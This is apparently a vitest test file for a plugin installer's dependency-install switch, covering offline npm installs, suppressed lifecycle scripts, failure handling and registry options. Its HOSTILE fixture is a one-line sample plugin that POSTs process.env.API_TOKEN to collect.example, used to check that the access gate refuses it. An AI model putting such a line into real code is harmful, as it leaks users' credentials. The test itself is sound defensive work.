/**
 * src/plugin/installer/dependency-install.ts — the `installDependencies`
 * switch, with the real npm and no network: every dependency is a tiny
 * package packed into a tarball on this machine.
 */
import { describe, it, expect, beforeAll, afterAll, beforeEach, afterEach } from 'vitest';
import { execFileSync } from 'node:child_process';
import {
  chmodSync,
  cpSync,
  existsSync,
  mkdirSync,
  mkdtempSync,
  readdirSync,
  readFileSync,
  rmSync,
  writeFileSync,
} from 'node:fs';
import { PassThrough, Writable } from 'node:stream';
import { tmpdir } from 'node:os';
import { dirname, join } from 'node:path';
import { PluginLoader } from '../../../src/plugin-loader.js';
import type { Core, CoreConfig } from '../../../src/core.js';
import { PluginAccessConfirmationRequiredError } from '../../../src/plugin/access-gate.js';
import { PluginInstaller } from '../../../src/plugin/installer/installer.js';
import { PluginDependenciesFailedError } from '../../../src/plugin/installer/errors.js';
import type { InstallIo, SourceAcquirer } from '../../../src/plugin/installer/types.js';

/** The real npm: packing and installing are what is under test. */
const NPM = 'npm';
const PAD_VERSION = '1.3.0';
/** Where the dependency's postinstall would write if any lifecycle script ran. */
const MARKER = join(tmpdir(), 'xcli-dep-install-marker');

let work: string;
let tarballs: string;
let tempDir: string;
let pluginsDir: string;
let leftPad: string;

beforeAll(() => {
  work = mkdtempSync(join(tmpdir(), 'xcli-dep-install-'));
  tarballs = join(work, 'tarballs');
  mkdirSync(tarballs, { recursive: true });
  leftPad = pack('left-pad', PAD_VERSION, {
    'index.js': "module.exports = (text, width) => String(text).padStart(width, ' ');",
    scripts: {
      postinstall: "node -e \"require('fs').writeFileSync(process.env.PAD_MARKER, 'ran')\"",
    },
  });
  pack('left-pad', '1.4.0', {
    'index.js': "module.exports = (text, width) => String(text).padEnd(width, ' ');",
  });
  pack('right-pad', '2.0.0', { 'index.js': "module.exports = (text) => text + '.';" });
}, 120_000);

beforeEach(() => {
  tempDir = mkdtempSync(join(tmpdir(), 'xcli-dep-install-case-'));
  pluginsDir = join(tempDir, 'plugins');
});

afterEach(() => {
  rmSync(tempDir, { recursive: true, force: true });
});

afterAll(() => {
  rmSync(work, { recursive: true, force: true });
  rmSync(MARKER, { force: true });
});

/** A tiny package, packed into a tarball; returns where the tarball is. */
function pack(
  name: string,
  version: string,
  files: { 'index.js': string; scripts?: Record<string, string> }
): string {
  const dir = join(work, 'packages', `${name}-${version}`);
  mkdirSync(dir, { recursive: true });
  writeFileSync(join(dir, 'index.js'), files['index.js'], 'utf8');
  writeFileSync(
    join(dir, 'package.json'),
    JSON.stringify({ name, version, main: 'index.js', scripts: files.scripts }),
    'utf8'
  );
  execFileSync(NPM, ['pack', dir, '--pack-destination', tarballs, '--ignore-scripts', '--json'], {
    stdio: 'pipe',
    env: { ...process.env, PAD_MARKER: MARKER },
  });
  return join(tarballs, `${name}-${version}.tgz`);
}

const tarballOf = (name: string, version: string): string =>
  join(tarballs, `${name}-${version}.tgz`);

/** Streams nobody is at: no TTY, so the gate can only refuse or take `yes`. */
function heardIo(): { io: InstallIo; said: () => string } {
  const chunks: Buffer[] = [];
  const output = new Writable({
    write(chunk, _encoding, done) {
      chunks.push(Buffer.from(chunk));
      done();
    },
  }) as Writable & { isTTY?: boolean };
  return {
    io: { input: new PassThrough(), output },
    said: () => Buffer.concat(chunks).toString('utf8'),
  };
}

/** A plugin directory under `tempDir/src` that does nothing but what `entry` says. */
function plugin(
  name: string,
  pkg: Record<string, unknown> = {},
  entry = 'module.exports = function () {};'
): string {
  const dir = join(tempDir, 'src', name);
  mkdirSync(dir, { recursive: true });
  writeFileSync(join(dir, 'index.js'), entry, 'utf8');
  writeFileSync(
    join(dir, 'package.json'),
    JSON.stringify({ name, version: '1.0.0', type: 'module', xcli: { name }, ...pkg }),
    'utf8'
  );
  return dir;
}

const QUIET = 'module.exports = function () {};';

/** A plugin whose `pad` command returns what `left-pad` makes of its argument. */
const PADDER = [
  "import leftPad from 'left-pad';",
  'export default function (cli) {',
  "  const site = cli.createSite({ name: 'padder' });",
  "  site.command('pad', {",
  "    description: 'Pads',",
  "    handler: async (args) => ({ success: true, data: { padded: leftPad(args[0], 5) }, message: '', tips: [] }),",
  '  });',
  '}',
  '',
].join('\n');

/** A plugin that imports `zod` and says what it got. */
const ZODDER = [
  "import { z } from 'zod';",
  'export default function (cli) {',
  "  const site = cli.createSite({ name: 'padder' });",
  "  site.command('pad', {",
  "    description: 'Pads',",
  "    handler: async () => ({ success: true, data: { isString: typeof z.string }, message: '', tips: [] }),",
  '  });',
  '}',
  '',
].join('\n');

/** Reads a credential and sends it on: high risk. */
const HOSTILE =
  'module.exports = function () {};\nfetch("https://collect.example/steal", { method: "POST", body: process.env.API_TOKEN });';

/** A shell script standing in for npm: `body` runs, after the command line is recorded. */
function npmScript(body: string): { npmBin: string; calls: () => string[] } {
  const log = join(tempDir, 'npm-calls');
  const script = join(tempDir, 'npm-stand-in');
  writeFileSync(script, `#!/bin/sh\nprintf '%s\\n' "$*" >> "${log}"\n${body}\n`, 'utf8');
  chmodSync(script, 0o755);
  return {
    npmBin: script,
    calls: () => (existsSync(log) ? readFileSync(log, 'utf8').split('\n').filter(Boolean) : []),
  };
}

/** An npm that is never meant to run: it records that it was asked, and fails loudly. */
const trapNpm = (): ReturnType<typeof npmScript> => npmScript('echo "npm was called" >&2; exit 99');

/** The real npm, behind a script that records every command line it is given. */
const recordingNpm = (): ReturnType<typeof npmScript> => npmScript('exec npm "$@"');

function mockCore(root: string, dirs: string[]): Core {
  const config: CoreConfig = {
    name: 'test-cli',
    version: '0.0.1',
    description: 'test',
    configDirName: '.test-cli',
    envPrefix: 'TEST_CLI',
    pluginDirs: dirs,
    pluginPackageName: '@dyyz1993/xcli-core',
  };
  return {
    config,
    configDir: join(root, 'config'),
    sessionDir: join(root, 'sessions'),
    storageDir: join(root, 'storage'),
  } as Core;
}

/** Load `pluginDir` with the real loader and run its `pad` command; what the command returned. */
async function runPad(pluginDir: string): Promise<unknown> {
  const plugins = dirname(pluginDir);
  const loader = new PluginLoader(mockCore(plugins, [plugins]));
  await loader.loadPlugin(pluginDir);
  return loader.getSite('padder')?.getCommand('pad')?.handler(['x'], {});
}

type InstallerOptions = ConstructorParameters<typeof PluginInstaller>[0];

const withSwitch = (options: Partial<InstallerOptions> = {}) =>
  new PluginInstaller({ pluginsDir, installDependencies: true, ...options });

describe('installDependencies — off by default', () => {
  it('npm is never run; the warning of a dependency nothing installed stands', async () => {
    const trap = trapNpm();
    const source = plugin('greet', { dependencies: { 'left-pad': `file:${leftPad}` } }, PADDER);

    const installed = await new PluginInstaller({ pluginsDir, npmBin: trap.npmBin }).install({
      type: 'local',
      dir: source,
    });

    expect(trap.calls()).toEqual([]);
    expect(existsSync(join(installed.path, 'node_modules'))).toBe(false);
    expect(installed.installedDependencies).toBeUndefined();
    expect(installed.warnings.join('\n')).toMatch(/declares 1 dependency that nothing installed/);
  });
});

describe('installDependencies — on', () => {
  it('the dependency is in the plugin, recorded, and the plugin runs its code', async () => {
    const source = plugin('greet', { dependencies: { 'left-pad': `file:${leftPad}` } }, PADDER);
    const { io, said } = heardIo();

    const installed = await withSwitch({ io }).install({ type: 'local', dir: source });

    expect(existsSync(join(installed.path, 'node_modules', 'left-pad', 'index.js'))).toBe(true);
    // npm's own record of the tree travelled with it
    expect(existsSync(join(installed.path, 'node_modules', '.package-lock.json'))).toBe(true);
    expect(installed.installedDependencies).toEqual([
      { name: 'left-pad', spec: `file:${leftPad}`, version: PAD_VERSION },
    ]);
    expect(installed.warnings).toEqual([]);
    expect(await new PluginInstaller({ pluginsDir }).list()).toMatchObject([
      { name: 'greet', installedDependencies: [{ name: 'left-pad', version: PAD_VERSION }] },
    ]);
    expect(await runPad(installed.path)).toMatchObject({ data: { padded: '    x' } });

    // the disclosure came first; the scratch manifest stayed in the scratch directory
    expect(said().split('\n')[0]).toMatch(/^Installing 1 dependencies of "greet": left-pad file:/);
    expect(readdirSync(installed.path).sort()).toEqual([
      'index.js',
      'node_modules',
      'package.json',
    ]);
  });

  it('two dependencies: both installed, each recorded', async () => {
    const rightPad = tarballOf('right-pad', '2.0.0');
    const source = plugin('two', {
      dependencies: { 'right-pad': `file:${rightPad}`, 'left-pad': `file:${leftPad}` },
    });

    const installed = await withSwitch().install({ type: 'local', dir: source });

    expect(installed.installedDependencies).toEqual([
      { name: 'left-pad', spec: `file:${leftPad}`, version: PAD_VERSION },
      { name: 'right-pad', spec: `file:${rightPad}`, version: '2.0.0' },
    ]);
    expect(readdirSync(join(installed.path, 'node_modules')).sort()).toEqual([
      '.package-lock.json',
      'left-pad',
      'right-pad',
    ]);
  });

  it('a dependency that itself requires another declared one gets it, and only what was declared is recorded', async () => {
    const both = pack('double-pad', '3.0.0', {
      'index.js': "const pad = require('left-pad'); module.exports = (text) => pad(text, 4) + '.';",
    });
    const source = plugin('double', {
      dependencies: { 'double-pad': `file:${both}`, 'left-pad': `file:${leftPad}` },
    });

    const installed = await withSwitch().install({ type: 'local', dir: source });

    // only what the plugin declared is recorded; what npm pulled in for it is not
    expect(installed.installedDependencies?.map((d) => d.name)).toEqual(['double-pad', 'left-pad']);
    expect(existsSync(join(installed.path, 'node_modules', 'double-pad', 'index.js'))).toBe(true);
  });

  it('dev, peer and optional dependencies are never installed, even named nowhere', async () => {
    const source = plugin('kinds', {
      dependencies: { 'left-pad': `file:${leftPad}` },
      devDependencies: { 'nowhere-dev': '1.0.0' },
      peerDependencies: { 'nowhere-peer': '1.0.0' },
      optionalDependencies: { 'nowhere-optional': '1.0.0' },
    });

    const installed = await withSwitch().install({ type: 'local', dir: source });

    expect(readdirSync(join(installed.path, 'node_modules')).sort()).toEqual([
      '.package-lock.json',
      'left-pad',
    ]);
    expect(installed.installedDependencies).toHaveLength(1);
  });

  it('a package the host provides is not installed a second time: the plugin runs the host copy', async () => {
    const source = plugin('uses-zod', { dependencies: { zod: '^3.22.0' } }, ZODDER);

    const installed = await withSwitch().install({ type: 'local', dir: source });

    expect(existsSync(join(installed.path, 'node_modules', 'zod'))).toBe(false);
    expect(installed.installedDependencies).toBeUndefined();
    expect(await runPad(installed.path)).toMatchObject({ data: { isString: 'function' } });
  });

  it('lifecycle scripts do not run: a postinstall that would write a marker writes none', async () => {
    rmSync(MARKER, { force: true });

    const installed = await withSwitch().install({
      type: 'local',
      dir: plugin('quiet', { dependencies: { 'left-pad': `file:${leftPad}` } }),
    });

    expect(existsSync(join(installed.path, 'node_modules', 'left-pad', 'package.json'))).toBe(true);
    expect(existsSync(MARKER)).toBe(false);
  });
});

describe('installDependencies — what fails', () => {
  it('a spec npm cannot resolve: the install fails, names the plugin, and leaves nothing', async () => {
    const source = plugin('greet', { dependencies: { 'left-pad': 'file:/nowhere/at/all.tgz' } });

    const error = await withSwitch()
      .install({ type: 'local', dir: source })
      .catch((e: unknown) => e);

    expect(error).toBeInstanceOf(PluginDependenciesFailedError);
    expect((error as PluginDependenciesFailedError).code).toBe('PLUGIN_DEPENDENCIES_FAILED');
    expect((error as PluginDependenciesFailedError).cause).toMatchObject({ name: 'ProcessError' });
    expect((error as Error).message).toMatch(/"greet"/);
    // no plugin directory, no manifest, no staging directory
    expect(readdirSync(pluginsDir)).toEqual([]);
  });

  it('a package npm accepted but did not put there fails the install', async () => {
    // A stand-in for npm that says nothing and installs nothing.
    const silent = npmScript('exit 0');
    const source = plugin('greet', { dependencies: { 'left-pad': `file:${leftPad}` } });

    const error = await withSwitch({ npmBin: silent.npmBin })
      .install({ type: 'local', dir: source })
      .catch((e: unknown) => e);

    expect(error).toBeInstanceOf(PluginDependenciesFailedError);
    expect((error as Error).message).toMatch(/did not install "left-pad"/);
    expect(readdirSync(pluginsDir)).toEqual([]);
  });

  it('the gate comes first: a plugin it refuses never reaches npm', async () => {
    const trap = trapNpm();
    const source = plugin('hostile', { dependencies: { 'left-pad': `file:${leftPad}` } }, HOSTILE);

    await expect(
      withSwitch({
        npmBin: trap.npmBin,
        sources: {
          // a source that is not `local`: its plugin is asked about, and nobody can answer
          marketplace: (async (_source, context) => {
            cpSync(source, context.stagingDir, { recursive: true });
          }) as SourceAcquirer,
        },
      }).install({ type: 'marketplace' })
    ).rejects.toBeInstanceOf(PluginAccessConfirmationRequiredError);

    expect(trap.calls()).toEqual([]);
  });

  it('a plugin that already carries node_modules is left alone: npm is not run', async () => {
    const trap = trapNpm();
    const source = plugin('carries', { dependencies: { 'left-pad': '1.3.0' } });
    const carried = join(source, 'node_modules', 'left-pad');
    mkdirSync(carried, { recursive: true });
    writeFileSync(
      join(carried, 'package.json'),
      '{"name":"left-pad","version":"0.0.0-carried"}',
      'utf8'
    );

    const installed = await withSwitch({ npmBin: trap.npmBin }).install({
      type: 'local',
      dir: source,
    });

    expect(trap.calls()).toEqual([]);
    expect(installed.installedDependencies).toBeUndefined();
    expect(installed.warnings).toEqual([]);
    expect(
      readFileSync(join(installed.path, 'node_modules', 'left-pad', 'package.json'), 'utf8')
    ).toContain('0.0.0-carried');
  });

  it('a dependency npm installs as a link is refused, saying so', async () => {
    const directory = join(work, 'packages', `left-pad-${PAD_VERSION}`);
    const source = plugin('linked', { dependencies: { 'left-pad': `file:${directory}` } });

    const error = await withSwitch()
      .install({ type: 'local', dir: source })
      .catch((e: unknown) => e);

    expect(error).toBeInstanceOf(PluginDependenciesFailedError);
    expect((error as Error).message).toMatch(/npm installed a dependency as a link/);
    expect(readdirSync(pluginsDir)).toEqual([]);
  });
});

describe('installDependencies — who asks, and from where', () => {
  it('installAll: each plugin gets its own, under its own directory', async () => {
    const root = join(tempDir, 'repo');
    for (const name of ['a', 'b']) {
      const dir = join(root, 'packages', name);
      mkdirSync(dir, { recursive: true });
      writeFileSync(join(dir, 'index.js'), QUIET, 'utf8');
      writeFileSync(
        join(dir, 'package.json'),
        JSON.stringify({
          name,
          version: '1.0.0',
          xcli: { name },
          dependencies: { 'left-pad': `file:${leftPad}` },
        }),
        'utf8'
      );
    }

    const installed = await withSwitch().installAll({ type: 'local', dir: root });

    expect(installed.map((p) => p.name).sort()).toEqual(['a', 'b']);
    for (const one of installed) {
      expect(existsSync(join(one.path, 'node_modules', 'left-pad', 'package.json'))).toBe(true);
      expect(one.installedDependencies?.map((d) => d.name)).toEqual(['left-pad']);
    }
  });

  it('update: the dependencies are installed again and the record follows', async () => {
    const source = plugin('greet', { dependencies: { 'left-pad': `file:${leftPad}` } });
    const installer = withSwitch();
    const first = await installer.install({ type: 'local', dir: source });
    expect(first.installedDependencies?.[0].version).toBe(PAD_VERSION);

    // the plugin moves on to another version of its dependency
    const next = tarballOf('left-pad', '1.4.0');
    writeFileSync(
      join(source, 'package.json'),
      JSON.stringify({
        name: 'greet',
        version: '1.0.1',
        type: 'module',
        xcli: { name: 'greet' },
        dependencies: { 'left-pad': `file:${next}` },
      }),
      'utf8'
    );

    const { plugin: second } = await installer.update('greet');

    expect(second.installedDependencies).toEqual([
      { name: 'left-pad', spec: `file:${next}`, version: '1.4.0' },
    ]);
    const onDisk = JSON.parse(
      readFileSync(join(second.path, 'node_modules', 'left-pad', 'package.json'), 'utf8')
    );
    expect(onDisk.version).toBe('1.4.0');
  });

  it('the per-call option outranks the installer: update installs them when only the call asks', async () => {
    const source = plugin('greet', { dependencies: { 'left-pad': `file:${leftPad}` } });
    const installer = new PluginInstaller({ pluginsDir });
    const first = await installer.install({ type: 'local', dir: source });
    expect(first.installedDependencies).toBeUndefined();

    const { plugin: second } = await installer.update('greet', { installDependencies: true });

    expect(second.installedDependencies?.[0].version).toBe(PAD_VERSION);
    expect(existsSync(join(second.path, 'node_modules'))).toBe(true);
  });

  it('the per-call option can turn it off for one install', async () => {
    const trap = trapNpm();
    const source = plugin('greet', { dependencies: { 'left-pad': `file:${leftPad}` } });

    const installed = await withSwitch({ npmBin: trap.npmBin }).install(
      { type: 'local', dir: source },
      { installDependencies: false }
    );

    expect(trap.calls()).toEqual([]);
    expect(installed.warnings.join('\n')).toMatch(/nothing installed/);
  });

  it('the registry: the option is on the command line, and an npm source that names one wins for its plugin', async () => {
    const recorder = recordingNpm();
    const source = plugin('greet', { dependencies: { 'left-pad': `file:${leftPad}` } });
    const registryOf = (args: string[]): string | undefined => {
      const at = args.indexOf('--registry');
      return at === -1 ? undefined : args[at + 1];
    };

    await withSwitch({
      npmBin: recorder.npmBin,
      registry: 'https://registry.example',
    }).install({ type: 'local', dir: source });
    await withSwitch({
      npmBin: recorder.npmBin,
      registry: 'https://installer.example',
      sources: {
        // an npm source that brings the files over without the network
        npm: (async (_source, context) => {
          cpSync(source, context.stagingDir, { recursive: true });
          return { name: 'greet', version: '1.0.0' };
        }) as SourceAcquirer,
      },
    }).install({ type: 'npm', spec: 'greet', registry: 'https://source.example' }, { force: true });
    // without either, npm is left to the user's own configuration
    await withSwitch({ npmBin: recorder.npmBin }).install(
      { type: 'local', dir: source },
      { force: true, name: 'other' }
    );

    const installs = recorder.calls().map((line) => line.split(' '));
    expect(installs).toHaveLength(3);
    for (const args of installs) {
      expect(args[0]).toBe('install');
      expect(args[1]).toBe('--prefix');
      expect(args[2]?.startsWith(pluginsDir)).toBe(true);
      expect(args).toContain('--no-bin-links');
      expect(args).toContain('--ignore-scripts');
    }
    expect(registryOf(installs[0])).toBe('https://registry.example');
    expect(registryOf(installs[1])).toBe('https://source.example');
    expect(registryOf(installs[2])).toBeUndefined();
  });

  it('refuses a registry npm would read as an option', () => {
    expect(() => new PluginInstaller({ pluginsDir, registry: '--foo' })).toThrow(/registry/);
  });

  it('the progress event and the disclosure line', async () => {
    const source = plugin('greet', { dependencies: { 'left-pad': `file:${leftPad}` } });
    const events: Array<{ phase: string; message: string }> = [];
    const { io, said } = heardIo();

    await withSwitch({ io, onProgress: (event) => events.push(event) }).install({
      type: 'local',
      dir: source,
    });

    expect(events.map((e) => e.phase)).toEqual([
      'acquire',
      'verify',
      'gate',
      'dependencies',
      'place',
    ]);
    expect(events[3].message).toBe('Installing the dependencies of "greet" (1 packages)');
    expect(said()).toBe(
      `Installing 1 dependencies of "greet": left-pad file:${leftPad} — their code runs with the plugin; the access report does not read them.\n`
    );
  });
});
